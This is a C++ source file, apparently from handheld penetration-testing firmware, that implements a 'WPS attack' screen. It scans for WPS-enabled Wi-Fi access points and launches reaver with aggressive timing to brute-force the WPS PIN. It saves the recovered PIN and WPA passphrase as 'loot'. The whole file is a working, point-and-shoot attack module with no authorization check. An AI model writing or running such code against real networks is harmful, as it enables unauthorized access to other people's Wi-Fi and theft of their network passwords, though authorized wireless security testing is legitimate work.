/*
 * SPDX-FileCopyrightText: 2026 M5Stack Technology CO LTD
 *
 * SPDX-License-Identifier: MIT
 */

#include "wps_attack_screen.h"

#include "asset_manager.h"
#include "bindings.h"
#include "capabilities.h"
#include "focus_list.h"
#include "loot.h"
#include "network.h"
#include "theme.h"
#include "wifi_monitor.h"

#include <sstream>

namespace screen {

WpsAttackScreen::WpsAttackScreen(ModuleContext& context) : ModuleScreen(context) {}

WpsAttackScreen::~WpsAttackScreen() {
    stop_module();
}

void WpsAttackScreen::start_module() {
    if (!platform::binary_exists("reaver") || !platform::binary_exists("iw")) {
        set_state(State::Unavailable, "`reaver`/`iw` not installed (packages: reaver, iw).");
        return;
    }
    // WPS PIN attack needs the radio on the target's channel in monitor mode.
    interface_ = platform::pick_monitor_interface();
    if (interface_.empty()) {
        // Hosts with a single radio may still attack WPS: temporarily drop
        // the uplink into monitor mode and restore it afterwards.
        interface_ = platform::default_route_interface();
    }
    if (interface_.empty()) {
        set_state(State::Unavailable, "No wireless interface found.");
        return;
    }
    stopped_ = false;
    scan_output_.clear();
    output_.clear();
    targets_.clear();
    set_state(State::Running, "");
    phase_ = Phase::Scan;
    if (status_label_) {
        lv_label_set_text(status_label_, ("Scanning for WPS APs on " + interface_ + " ...").c_str());
    }
    const std::string script =
        "export PATH=\"$PATH:/usr/local/sbin:/usr/sbin:/sbin\"; ip link set " + interface_ +
        " up 2>/dev/null || true; timeout 30 iw dev " + interface_ + " scan 2>&1";
    if (!runner_.start({"/bin/sh", "-c", script}, &WpsAttackScreen::on_output_trampoline, this, {}, true)) {
        set_state(State::Failed, "Could not start scan.");
    }
}

void WpsAttackScreen::stop_module() {
    if (stopped_) {
        return;
    }
    stopped_ = true;
    runner_.stop();
    if (!monitor_iface_.empty()) {
        platform::cleanup_monitor(interface_, monitor_iface_);
        monitor_iface_.clear();
    }
    phase_ = Phase::Scan;
}

void WpsAttackScreen::build_module(lv_obj_t* module_area) {
    const lv_font_t* font = assets().load_standard_font(10, app::StandardFontWeight::Regular);
    const lv_font_t* face = font ? font : &lv_font_montserrat_10;

    status_label_ = lv_label_create(module_area);
    lv_obj_set_pos(status_label_, 4, 1);
    lv_obj_set_width(status_label_, 312);
    lv_obj_set_height(status_label_, 14);
    lv_label_set_long_mode(status_label_, LV_LABEL_LONG_DOT);
    lv_obj_set_style_text_font(status_label_, face, 0);
    reactive::bind_theme(status_label_, view_model().dark_mode_subject(), reactive::ThemeRole::Text);

    list_ = new view::widgets::FocusList(module_area, view_model(), assets(), group());
    list_->build();
    lv_obj_set_height(list_->root(), 92);
    lv_obj_align(list_->root(), LV_ALIGN_TOP_MID, 0, 16);
    list_->set_on_activate([this](int32_t index) {
        if (phase_ == Phase::TargetList && index >= 0 && static_cast<std::size_t>(index) < targets_.size()) {
            start_reaver(targets_[static_cast<std::size_t>(index)]);
        }
    });

    result_label_ = lv_label_create(module_area);
    lv_obj_set_pos(result_label_, 4, 18);
    lv_obj_set_size(result_label_, 312, 88);
    lv_label_set_long_mode(result_label_, LV_LABEL_LONG_WRAP);
    lv_obj_set_style_text_font(result_label_, face, 0);
    reactive::bind_theme(result_label_, view_model().dark_mode_subject(), reactive::ThemeRole::Text);
    lv_obj_add_flag(result_label_, LV_OBJ_FLAG_HIDDEN);
}

void WpsAttackScreen::on_output_trampoline(void* owner, const std::string& text, bool exited) {
    static_cast<WpsAttackScreen*>(owner)->on_output(text, exited);
}

void WpsAttackScreen::on_output(const std::string& text, bool exited) {
    if (stopped_) {
        return;
    }
    if (phase_ == Phase::Scan) {
        if (scan_output_.size() < 512 * 1024) {
            scan_output_ += text;
        }
        if (exited) {
            populate_targets();
        }
        return;
    }
    if (phase_ == Phase::Attack) {
        if (output_.size() < 512 * 1024) {
            output_ += text;
        }
        if (result_label_) {
            lv_obj_remove_flag(result_label_, LV_OBJ_FLAG_HIDDEN);
            std::string tail = output_;
            if (tail.size() > 600) {
                tail = tail.substr(tail.size() - 600);
            }
            lv_label_set_text(result_label_, tail.c_str());
        }
        if (exited) {
            phase_ = Phase::Done;
            const model::WpsResult result = model::parse_reaver_output(output_);
            const std::string path = platform::new_loot_path("wifi", "wps_attack", ".txt");
            platform::write_loot_text(path, output_);
            if (result.pin_found) {
                if (status_label_) {
                    lv_label_set_text(status_label_, "WPS PIN recovered");
                }
                if (result_label_) {
                    std::ostringstream out;
                    out << "PIN: " << result.pin << "\nPSK: " << result.psk
                        << "\n\nFull log: " << path;
                    lv_label_set_text(result_label_, out.str().c_str());
                }
            }
            else {
                if (status_label_) {
                    lv_label_set_text(status_label_, "No WPS PIN found");
                }
                if (result_label_) {
                    std::string tail = output_;
                    if (tail.size() > 600) {
                        tail = tail.substr(tail.size() - 600);
                    }
                    lv_label_set_text(result_label_, ("Reaver finished without a PIN.\n\n" + tail).c_str());
                }
            }
        }
    }
}

void WpsAttackScreen::populate_targets() {
    targets_ = model::wps_targets_from_scan(scan_output_);
    show_targets();
}

void WpsAttackScreen::show_targets() {
    if (list_) {
        list_->clear();
    }
    if (targets_.empty()) {
        set_state(State::Failed, "No WPS-capable APs found in the scan.");
        return;
    }
    phase_ = Phase::TargetList;
    set_state(State::Running, "");
    if (status_label_) {
        lv_label_set_text(status_label_, "WPS-capable APs (best signal first):");
    }
    if (list_) {
        for (const model::WpsTarget& target : targets_) {
            std::ostringstream row;
            row << target.ssid << "  " << target.bssid << "  ch" << target.channel << "  "
                << target.signal_dbm << " dBm";
            list_->add_row(target.ssid.empty() ? target.bssid : target.ssid, row.str());
        }
        list_->focus_selected();
    }
}

void WpsAttackScreen::start_reaver(const model::WpsTarget& target) {
    stopped_ = false;
    output_.clear();
    phase_ = Phase::Attack;
    set_state(State::Running, "");
    if (status_label_) {
        lv_label_set_text(status_label_, ("Running reaver against " + target.bssid + " ...").c_str());
    }
    if (result_label_) {
        lv_obj_add_flag(result_label_, LV_OBJ_FLAG_HIDDEN);
    }
    // -N: no associated clients needed; -T 5/-d 2: aggressive timing.
    const std::vector<std::string> argv = {"reaver", "-i", interface_, "-b", target.bssid, "-vv", "-N", "-T",
                                           "5", "-d", "2", "-e", target.ssid};
    if (!runner_.start(argv, &WpsAttackScreen::on_output_trampoline, this, {}, true)) {
        set_state(State::Failed, "Could not start reaver.");
    }
}

std::unique_ptr<ModuleScreen> create_wps_attack_screen(ModuleContext& context) {
    return std::make_unique<WpsAttackScreen>(context);
}

} // namespace screen
